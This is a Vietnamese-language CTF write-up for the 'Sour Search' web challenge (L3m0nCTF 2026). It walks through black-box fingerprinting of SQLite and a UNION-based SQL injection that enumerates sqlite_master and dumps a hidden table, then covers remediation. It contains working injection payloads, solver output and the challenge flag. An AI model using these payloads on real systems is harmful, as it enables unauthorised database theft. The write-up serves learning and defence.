---
title: "Sour Search"
ctf_event: "l3m0n"
category: "web"
difficulty: "Medium"
points: 289
date: "2026-11-28"
operator: "r00tK1ngX"
flag: "L3m0n{82b61e106f2e562457d588fa7a487ef0}"
tags: [web, sqli, sqlite, union, blackbox]
---

# 🚩 [WRITEUP] Sour Search (WEB) — L3m0nCTF 2026

## 01. TỔNG QUAN TÁC CHIẾN (EXECUTIVE SUMMARY)
> **Tóm tắt ngắn gọn**: Ô tìm kiếm hương vị nối thẳng tham số `q` vào mệnh đề `LIKE` của
> SQLite mà không tham số hoá, lại render thông điệp lỗi SQL ra HTML ⇒ SQL injection kiểu UNION,
> đọc trực tiếp bảng ẩn `secret_vault` để lấy flag.

- **Mục tiêu**: `https://<instance>.l3m0nctf.xyz/` (instance của challenge id 129), black-box, không source.
- **Lỗ hổng chính**: SQL injection (SQLite) trong `GET /?q=` → UNION-based data exfiltration.
- **Kết quả**: `L3m0n{82b61e106f2e562457d588fa7a487ef0}` — nộp **1 lần**, `status: correct`,
  nhận **289 TRP**, `solved_by_me=true`, `attempts=1`.

---

## 02. TRINH SÁT & MỔ XẺ MÃ NGUỒN (RECON & ROOT CAUSE ANALYSIS)

### A. Triage ban đầu
```
GET /                      → 547 B, form GET method="get" action="/"
GET /?q=lemon              → bảng ID | Name | Description | Price
GET /static/style.css      → tĩnh, không có gì ẩn
robots.txt / .git / .env   → 404
```
Không file đính kèm, không endpoint ẩn: toàn bộ bề mặt là một tham số `q`.

### B. Mổ xẻ điểm gãy
Dò từng ký tự đặc biệt và đọc phản hồi:

| q | Phản hồi | Suy ra |
| :-- | :-- | :-- |
| `lemon` | 3 dòng khớp | tìm theo tên |
| `'` | `Error: unrecognized token: "'"` | **SQLite**, lỗi được echo ra HTML |
| `"` | 0 dòng, không lỗi | `"` là literal trong SQLite |
| `%` | **toàn bộ** 6 dòng | `q` nằm trong `LIKE '%<q>%'` |
| `' OR 1=1--` | toàn bộ 6 dòng | điều kiện nối thẳng, **không tham số hoá** |

Truy vấn nội bộ tái dựng được:
```sql
SELECT id, name, description, price FROM flavors WHERE name LIKE '%<q>%'
```

**Cơ chế lỗi**: chuỗi `q` được `%`-format/`+` nối vào SQL text thay vì bind parameter.
Hai lỗi phụ trợ khiến khai thác trở nên tầm thường:
1. `sqlite3` error message (`unrecognized token`, `SELECTs ... same number of result columns`)
   được render vào `<div class="error">` → có oracle để dò cấu trúc;
2. không có WAF/hạn chế ký tự → `UNION SELECT` đi thẳng.

---

## 03. TƯ DUY NGƯỜI RA ĐỀ (CHALLENGE AUTHOR MINDSET & INTENT)

- 🎯 **Ý đồ cốt lõi**: brief nói rõ *"No source is given — black-box. Figure out what the search box
  is doing under the hood"*. Tác giả (enolaHomes) muốn người chơi **dựng lại câu SQL từ hành vi**,
  không phải đọc code: `%` trả full bảng ⇒ biết là `LIKE`, `'` lộ `unrecognized token` ⇒ biết là SQLite.
  Đây là bài luyện "fingerprint bằng error + wildcard" chứ không phải bài SQLi nâng cao.

- 🕳️ **Bẫy / rabbit holes**:
  - HTML **escape đầy đủ** ở `value="..."` ⇒ đâm vào XSS/SSTI là mất thời gian; app Python-Jinja
    nhưng `{{7*7}}` không được template hoá lại (không SSTI).
  - Bảng `flavors` có 6 dòng "hợp lệ" — nếu chỉ `' OR 1=1--` sẽ tưởng đã lấy hết dữ liệu và dừng.
    Bảng thật (`secret_vault`) chỉ lộ khi **liệt kê `sqlite_master`**.
  - Không có `flag` trong bảng `flavors`; tên bảng `secret_vault` là "đúng bài", không phải decoy.
  - Giá hiển thị dạng `$3.00` — dễ nhầm cột 4 là numeric, nhưng UNION cho thấy cả 4 cột đều nhận text.

- ⚡ **Intended vs Unintended**: giải đúng intended (UNION qua `LIKE`). Không có đường tắt khác:
  không có endpoint admin, không có file tĩnh chứa DB, không có debug console.

---

## 04. QUY TRÌNH KHAI THÁC CHI TIẾT (STEP-BY-STEP EXPLOITATION)

1. **Xác nhận inject + đếm cột**
   ```
   ?q=%' UNION SELECT 1,2,3,4--      → hiện đủ 4 giá trị 1..4
   ?q=%' UNION SELECT 1,2,3,4,5--    → Error: ... same number of result columns
   ```
2. **Liệt kê bảng**
   ```
   ?q=%' UNION SELECT 1,name,3,4 FROM sqlite_master--
   → flavors, secret_vault
   ```
3. **Đọc schema**
   ```
   ?q=%' UNION SELECT 1,hex(sql),3,4 FROM sqlite_master WHERE name='secret_vault'--
   → CREATE TABLE secret_vault (id INTEGER PRIMARY KEY, label TEXT NOT NULL, value TEXT NOT NULL)
   ```
4. **Dump flag dạng hex** (tránh HTML-escape/newline cắt chuỗi khi parse `<td>`)
   ```
   ?q=%' UNION SELECT 1,hex(value),3,4 FROM secret_vault WHERE label='flag'--
   → 4C336D306E7B...7D  →  L3m0n{82b61e106f2e562457d588fa7a487ef0}
   ```
5. **Kiểm chứng chéo** bằng truy vấn độc lập (không lặp payload):
   ```
   ?q=%' UNION SELECT 1,value||'|'||length(value)||'|'||hex(substr(value,1,6))||'|'||hex(substr(value,-1,1)),3,4
      FROM secret_vault WHERE label='flag'--
   → L3m0n{...}|39|4C336D306E7B|7D     (39 ký tự, mở "L3m0n{", đóng "}")
   ```
6. **Nộp**:
   ```
   POST /api/v1/challenges/attempt  {"challenge_id":129,"submission":"L3m0n{82b61e106f2e562457d588fa7a487ef0}"}
   → {"status":"correct","value":289,"solves":101}
   GET /api/v1/challenges/129 → solved_by_me=true, attempts=1
   ```

### 💻 PoC hoàn chỉnh
`./solve.py` chạy được một phát từ URL instance tới flag (đã test thật, output bên dưới):
```bash
python3 solve.py https://<instance>.l3m0nctf.xyz/
# [+] SQLi confirmed: 4 result columns, SQLite (error messages echoed back)
# [+] sqlite_master: ['...', 'flavors', 'secret_vault']
# [+] schema secret_vault: CREATE TABLE secret_vault ( id INTEGER PRIMARY KEY, label TEXT NOT NULL, value TEXT NOT NULL )
# [+] flag: L3m0n{82b61e106f2e562457d588fa7a487ef0}
# [*] len=39  head='L3m0n{'  tail='}'
```
Lưu ý kỹ thuật: thứ tự dòng trong kết quả UNION **không ổn định** (dòng inject chèn vào giữa
bảng `flavors`), nên script lọc theo cột nhận diện (cột 2 bắt đầu `L3m0n{`) thay vì lấy dòng đầu.

---

## 05. CHIẾN LỢI PHẨM & CỜ ĐÃ CHIẾM ĐOẠT (FLAG CAPTURE)
```text
L3m0n{82b61e106f2e562457d588fa7a487ef0}
```
- Nguồn: `secret_vault.value` (label = `flag`), đọc qua UNION hex.
- Xác nhận nền tảng: `status: correct`, value 289, `solved_by_me=true`, `attempts=1`.

---

## 06. KIẾN THỨC VÀ BÀI HỌC RÚT RA (KEY TAKEAWAYS & LESSONS LEARNED)
- 🧠 **Fingerprint bằng hành vi**: `%` trả full bảng = có `LIKE`; `'` báo `unrecognized token` = SQLite
  (MySQL sẽ là `syntax error ... near`). Chỉ 2 request là đủ chốt engine + cấu trúc điều kiện.
- 🧠 **Luôn liệt kê `sqlite_master`** trước khi kết luận "bảng chỉ có chừng này dòng": `' OR 1=1--`
  trả 6 dòng flavors trông rất "đủ".
- 🛠️ **Hex hoá mọi thứ khi exfil qua HTML**: `hex(value)`, `length(value)`, `hex(substr(...))` để
  kiểm tra độ dài/tiền tố/hậu tố mà không bị escape (`&#39;`, `&#34;`) hay newline cắt mất.
- ⚠️ **Sai lầm đã tránh**: parse bằng regex `<td>(.*?)</td>` **không có `re.S`** sẽ cắt mất giá trị
  nhiều dòng (schema `CREATE TABLE ... (\n ... )`); phải dùng `re.S` rồi hex-decode.
- ⚠️ **Không submit trước khi khoá**: flag được xác nhận 2 lần (hex dump + substr/length), rồi mới nộp
  ⇒ `attempts=1`.

---

## 07. GÓC NHÌN PHÒNG THỦ (REMEDIATION & SECURE DESIGN)
- 🛡️ **Vá triệt để**: dùng parameter binding, không nối chuỗi:
  ```python
  cur.execute("SELECT id,name,description,price FROM flavors WHERE name LIKE ?", (f"%{q}%",))
  ```
  Wildcard do ứng dụng kiểm soát, `%`/`_` trong input người dùng phải escape nếu muốn literal.
- 🔒 **Defense-in-depth**:
  1. Tắt hiển thị lỗi DB ra client (`debug=False`, log server-side);
  2. Tài khoản DB chỉ có `SELECT` trên `flavors`, **không** đọc được `secret_vault`
     (tách schema/quyền theo chức năng);
  3. Không lưu secret (flag) trong cùng database với dữ liệu công khai — đặt ở secret manager/file
     chỉ root đọc;
  4. Rate-limit + WAF cho tham số tìm kiếm (chặn `UNION`, comment `--`), nhưng đây chỉ là lớp phụ.
